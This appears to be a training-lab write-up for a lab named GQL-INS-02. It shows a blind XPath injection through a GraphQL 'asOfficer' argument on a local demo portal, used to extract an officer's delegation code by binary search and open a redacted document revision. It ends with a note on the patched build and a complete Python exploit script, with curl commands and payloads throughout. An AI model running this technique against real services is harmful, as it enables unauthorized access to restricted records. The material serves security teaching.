# GQL-INS-02 · Document revisions for records officers to a redaction key

**Goal:** obtain the per-reset redaction key of the redacted revision of the Gifts and Hospitality Policy (2024).
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding. **API:** Workplace GraphQL, `http://127.0.0.1:8780/graphql` (introspection on), and the portal's pages.
**Account:** jordan.reyes (an API token, and a portal session for the page).
**Way in:** an argument that only introspection shows: `Document.revisions(asOfficer:)`.
**Chain:** GraphQL introspection (the argument and the query that opens revisions) → the Legal and Compliance page
(the Records Manager's staff number) → GraphQL blind injection without quotes (the delegation code, with XPath 1.0
numeric comparisons) → GraphQL (the redaction key).

## 1. Sign in to the API

```http
POST /api/auth/token HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/xml

<tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
```

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
```

The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every GraphQL call below sends `Authorization: Bearer
$TOKEN` (a signed-in browser session with the `X-CSRF-Token` header works as well).

## 2. Step 1 (GraphQL): an argument the web client never sends

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ __type(name: \"Document\") { fields { name description args { name } } } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ __type(name: \"Document\") { fields { name description args { name } } } }"
}
JSON
```

`Document.revisions(asOfficer: ID): [DocumentRevision!]!`: "The document's revision history, oldest first. Records
officers pass asOfficer, their staff number (their employee id without the E), to include withdrawn and redacted
revisions." The document pages never send `asOfficer`. The Query type has the field that opens those revisions:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "{ __schema { queryType { fields { name description args { name description } } } } }"
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "{ __schema { queryType { fields { name description args { name description } } } } }"
}
JSON
```

`revision(id: ID!, delegation: String!): RevisionRecord`, "Open a withdrawn or redacted revision of a registry
document (records officers): the revision id and the delegation code of the officer who withdrew or redacted it."
`delegation` is "The officer's delegation code, as on their RM-04 delegation letter: DLG- followed by 8 digits."
`RevisionRecord.redactionKey` is "The key that opens a redacted revision's original in the Records Centre reading
room."

Find the policy and read its published history:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title } }",
  "variables": {
    "c": "<criteria><keywords>gifts hospitality</keywords></criteria>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title } }",
  "variables": {
    "c": "<criteria><keywords>gifts hospitality</keywords></criteria>"
  }
}
JSON
```

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($id: ID!, $officer: ID) { document(id: $id) { id title revisions(asOfficer: $officer) { id number date state editedBy note } } }",
  "variables": {
    "id": "DOC-2024-0040",
    "officer": null
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($id: ID!, $officer: ID) { document(id: $id) { id title revisions(asOfficer: $officer) { id number date state editedBy note } } }",
  "variables": {
    "id": "DOC-2024-0040",
    "officer": null
  }
}
JSON
```

```json
{
  "data": {
    "document": {
      "id": "DOC-2024-0040",
      "title": "Gifts and Hospitality Policy (2024)",
      "revisions": [
        {
          "id": "DOC-2024-0040-R1",
          "number": 1,
          "date": "2024-02-12",
          "state": "published",
          "editedBy": "Helena Sorensen",
          "note": "Version 1 issued."
        },
        {
          "id": "DOC-2024-0040-R2",
          "number": 2,
          "date": "2024-06-03",
          "state": "published",
          "editedBy": "Helena Sorensen",
          "note": "Gift limit raised to GBP 50; hospitality register added as appendix B."
        },
        {
          "id": "DOC-2024-0040-R5",
          "number": 5,
          "date": "2024-10-28",
          "state": "published",
          "editedBy": "Helena Sorensen",
          "note": "Version 2. Revision 3 was redacted by the Records Manager and revision 4 withdrawn (procedure RM-04)."
        }
      ]
    }
  }
}
```

Revisions 1, 2 and 5. Revision 5's note: "Version 2. Revision 3 was redacted by the Records Manager and revision 4 withdrawn (procedure RM-04)." Guessing the code is hopeless: a wrong one gets "The delegation
code is not correct for the officer who withdrew or redacted this revision." (`INVALID_CODE`), 10 attempts every 5
minutes, and the code has 10<sup>8</sup> values. It has to be read.

## 3. Step 2 (page): the Records Manager's staff number

Sign in to the portal and open Legal and Compliance (Directory > Departments, code `LEGAL`):

```http
GET /departments?code=LEGAL HTTP/1.1
Host: 127.0.0.1:8780
Cookie: nexacorp_portal_sid=<your session>
```

```bash
CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/login | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
curl -s -c jar -b jar -o /dev/null --data-urlencode "username=jordan.reyes" \
  --data-urlencode "password=$LAB_ACCOUNT_PASSWORD" --data-urlencode "csrf_token=$CSRF" http://127.0.0.1:8780/login
curl -s -b jar 'http://127.0.0.1:8780/departments?code=LEGAL'
```

**Caleb Rahman, Records Manager**, links to `/employees/E1015`: staff number `1015`.

## 4. Step 3 (GraphQL): blind, without a single quote (XPath 1.0 techniques)

`asOfficer: "1015"` lists all five revisions, revision 3 ("redacted", edited by "Records Manager") and revision 4
("withdrawn", edited by "Deputy records officer") included, although jordan.reyes is not a records officer.
`"1104"`, jordan's own number, lists three. The argument is trusted, but the view only shows notes; the redacted
original needs the code.

Probe the value:

- `1015 and @role='Records Manager'`: "asOfficer: a staff number (an employee id without the E)." (`VALIDATION`).
  Quotation marks are refused, and so are more than 60 characters.
- `1015 and 1=1`: five revisions. `1015 and 1=2`: three. An expression after the number is evaluated: the staff number
  is pasted unquoted into a condition on the officer, and the list's length answers yes or no.

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($id: ID!, $officer: ID) { document(id: $id) { revisions(asOfficer: $officer) { number } } }",
  "variables": {
    "id": "DOC-2024-0040",
    "officer": "1015 and 1=2"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($id: ID!, $officer: ID) { document(id: $id) { revisions(asOfficer: $officer) { number } } }",
  "variables": {
    "id": "DOC-2024-0040",
    "officer": "1015 and 1=2"
  }
}
JSON
```

```json
{
  "data": {
    "document": {
      "revisions": [
        {
          "number": 1
        },
        {
          "number": 2
        },
        {
          "number": 5
        }
      ]
    }
  }
}
```

The condition sits in the officer's own predicate, something like
`…/revision[@access='all' or /registry/records-management/officers/officer[@number=1015 and …][@active='true']]`,
so the officer element's attributes are in reach without a path. Named after the argument, `count(@delegation)=1`
holds; `string-length(@delegation)=12` holds (`DLG-` and 8 digits); `substring(@delegation,5)>=0` holds, so the
rest is a number (a string that is not a number compares false with everything).

XPath 1.0 compares numbers without quotes. Halve the range with `substring(@delegation,5)>=n`:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($id: ID!, $officer: ID) { document(id: $id) { revisions(asOfficer: $officer) { number } } }",
  "variables": {
    "id": "DOC-2024-0040",
    "officer": "1015 and substring(@delegation,5)>=50000000"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($id: ID!, $officer: ID) { document(id: $id) { revisions(asOfficer: $officer) { number } } }",
  "variables": {
    "id": "DOC-2024-0040",
    "officer": "1015 and substring(@delegation,5)>=50000000"
  }
}
JSON
```

Five revisions mean yes, three mean no. 0 to 99,999,999 takes 27 questions of at most 43 characters,
for example `>=50000000` no, `>=25000000` yes, `>=37500000` no, … until the code is pinned down: `DLG-32802113`
(it changes at every reset).

## 5. Step 4 (GraphQL): the redacted revision

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($id: ID!, $delegation: String!) { revision(id: $id, delegation: $delegation) { id state date editedBy note redactionKey } }",
  "variables": {
    "id": "DOC-2024-0040-R3",
    "delegation": "DLG-<the 8 digits>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($id: ID!, $delegation: String!) { revision(id: $id, delegation: $delegation) { id state date editedBy note redactionKey } }",
  "variables": {
    "id": "DOC-2024-0040-R3",
    "delegation": "DLG-<the 8 digits>"
  }
}
JSON
```

```json
{
  "data": {
    "revision": {
      "id": "DOC-2024-0040-R3",
      "state": "redacted",
      "date": "2024-09-18",
      "editedBy": "Records Manager",
      "note": "Appendix B redacted on legal advice: entries for the Orion Freight tender.",
      "redactionKey": "RDK-<per reset>"
    }
  }
}
```

The redaction key (`RDK-` and ten characters). The lab is solved. Revision 4 was withdrawn by a deputy records
officer, whose code is a different one, and withdrawn revisions have no redaction key.

## 6. The patched build

`asOfficer` must be a staff number (`^E?(\d{4})$`) and is honoured only when it is the caller's own and belongs
to an active records officer, both checked in code; the document id reaches the expression only as a quoted literal
and the revisions are filtered in code. `1015 and 1=1` gets `VALIDATION`, and `1015` from jordan.reyes lists the
three published revisions. `revision(id, delegation)` is the same in both builds.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-INS-02 reference solution: document revisions for records officers, to a redaction key.

1. GraphQL introspection: Document.revisions takes an argument the web client never sends, asOfficer (a records
   officer's staff number), and Query.revision(id, delegation) opens withdrawn and redacted revisions; its
   delegation argument gives the code's format (DLG- followed by 8 digits).
2. The published history of the Gifts and Hospitality Policy (2024) says the Records Manager redacted revision 3.
   Page: /departments?code=LEGAL names the Records Manager and links their profile (E1015: staff number 1015).
3. GraphQL, blind, without quotes (XPath 1.0 techniques): the staff number is pasted into the officer predicate
   unquoted. "1015 and <condition>" lists the officers-only revisions when the condition holds (5 revisions)
   and only the published ones when it does not (3). The digits of the officer's delegation code are read with
   numeric comparisons on substring(@delegation,5), so no quote is needed.
4. GraphQL: revision(id: "DOC-2024-0040-R3", delegation) returns the redaction key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "GQL-INS-02"
USERNAME = "jordan.reyes"
TITLE = "Gifts and Hospitality Policy (2024)"
MAX_OFFICER = 60
DOCUMENT_FIELDS = '{ __type(name: "Document") { fields { name args { name description } } } }'
QUERY_FIELDS = "{ __schema { queryType { fields { name args { name description } } } } }"
CODE_FORMAT = re.compile(r"\b([A-Z]{2,5}-) followed by (\d+) digits")
SEARCH = ("query ($c: XMLCriteria!) { searchDocuments(criteria: $c) { id title } }")
REVISIONS = ("query ($id: ID!, $officer: ID) { document(id: $id) { id title "
             "revisions(asOfficer: $officer) { id number state editedBy note } } }")
OPEN = ("query ($id: ID!, $delegation: String!) { revision(id: $id, delegation: $delegation) "
        "{ id state date editedBy note redactionKey } }")


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """A bearer token for GraphQL, a cookie session for the portal pages."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()
        self.calls = 0

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def graphql(self, query, variables=None):
        status, text = self.http("POST", "/graphql", json.dumps({"query": query, "variables": variables or {}}),
                                 {"Content-Type": "application/json", "Authorization": f"Bearer {self.token}"})
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def error_text(reply):
    return "; ".join(e.get("message", "") for e in reply.get("errors") or []) or "no data"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)
    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)

    # Step 1 (GraphQL): the argument only introspection shows, and the query that opens revisions.
    fields = {f["name"]: f for f in ((c.graphql(DOCUMENT_FIELDS).get("data") or {}).get("__type") or {}).get("fields")
              or []}
    queries = {f["name"]: {a["name"]: a["description"] or "" for a in f["args"]} for f in
               (((c.graphql(QUERY_FIELDS).get("data") or {}).get("__schema") or {}).get("queryType") or {}).get("fields")
               or []}
    args_of = {a["name"]: a["description"] for a in (fields.get("revisions") or {}).get("args") or []}
    opener = queries.get("revision") or {}
    if "asOfficer" not in args_of or list(opener) != ["id", "delegation"]:
        finish(False, reason="introspection shows no Document.revisions(asOfficer) and revision(id, delegation)")
    code_format = CODE_FORMAT.search(opener["delegation"])
    if not code_format:
        finish(False, reason="the delegation argument does not describe the code's format")
    prefix, digits = code_format.group(1), int(code_format.group(2))
    log(f"Document.revisions(asOfficer); revision(id, delegation: {prefix} and {digits} digits)")

    # The document and its published history: who redacted which revision.
    found = (c.graphql(SEARCH, {"c": "<criteria><keywords>gifts hospitality</keywords></criteria>"}).get("data") or {})
    doc = next((d["id"] for d in found.get("searchDocuments") or [] if d["title"] == TITLE), None)
    if not doc:
        finish(False, reason=f"no {TITLE} in the Document Registry")

    def revisions(officer=None):
        reply = c.graphql(REVISIONS, {"id": doc, "officer": officer})
        document = (reply.get("data") or {}).get("document")
        if document is None:
            return None, error_text(reply)
        return document["revisions"], None

    published, problem = revisions()
    if published is None:
        finish(False, reason=f"no revision history for {doc}: {problem}")
    log(f"{doc} published revisions: {[(r['number'], r['state'], r['note']) for r in published]}")
    role = next((m.group(1) for r in published for m in [re.search(r"redacted by the ([A-Z][\w ]+?)(?: and|[.,(])",
                                                                   r["note"] or "")] if m), None)
    if not role:
        finish(False, reason="the published history does not say who redacted the document")

    # Step 2 (page): the Legal and Compliance page names the officer and links their profile.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    status, page = c.http("GET", "/departments?code=LEGAL", page=True)
    member = next(((eid, html.unescape(name)) for eid, name, title in re.findall(
        r'<a href="/employees/(E\d{4})">([^<]+)</a>\s*<span class="muted">([^<]*)</span>', page)
        if html.unescape(title).lower() == role.lower()), None)
    if status != 200 or not member:
        finish(False, reason=f"no {role} on /departments?code=LEGAL (HTTP {status})")
    number = member[0][1:]
    log(f"the {role} is {member[1]} ({member[0]}): staff number {number}")

    # Step 3 (GraphQL, blind without quotes): the length of the list answers each question.
    def ask(condition):
        officer = f"{number} and {condition}"
        if len(officer) > MAX_OFFICER or "'" in officer or '"' in officer:
            finish(False, reason=f"question over {MAX_OFFICER} characters or with a quote: {officer}")
        rows, problem = revisions(officer)
        if rows is None:
            finish(False, reason=f"the revision history refused the question: {problem}")
        return len(rows) > len(published)

    if not (ask("1=1") and not ask("1=2")):
        finish(False, reason="the revision list does not change with the staff number's condition")
    log("the staff number is evaluated: the list grows when the condition holds")
    start = len(prefix) + 1
    if not ask(f"string-length(@delegation)={len(prefix) + digits}") or not ask(f"substring(@delegation,{start})>=0"):
        finish(False, reason=f"the officer's delegation is not {prefix} and {digits} digits")
    lo, hi = 0, 10 ** digits
    while hi - lo > 1:
        mid = (lo + hi) // 2
        if ask(f"substring(@delegation,{start})>={mid}"):
            lo = mid
        else:
            hi = mid
    delegation = f"{prefix}{lo:0{digits}d}"
    log(f"delegation code: {delegation} ({c.calls} requests)")

    # Step 4 (GraphQL): the redacted revision, opened with the delegation code.
    officers = revisions(number)[0] or []
    redacted = next((r["id"] for r in officers if r["state"] == "redacted"), None)
    if not redacted:
        finish(False, reason="no redacted revision in the officers' view")
    reply = c.graphql(OPEN, {"id": redacted, "delegation": delegation})
    opened = (reply.get("data") or {}).get("revision")
    if not opened or not opened.get("redactionKey"):
        finish(False, reason=f"revision {redacted} did not open: {error_text(reply)}")
    finish(True, document=doc, revision=redacted, delegation_code=delegation, redaction_key=opened["redactionKey"])


if __name__ == "__main__":
    main()
```
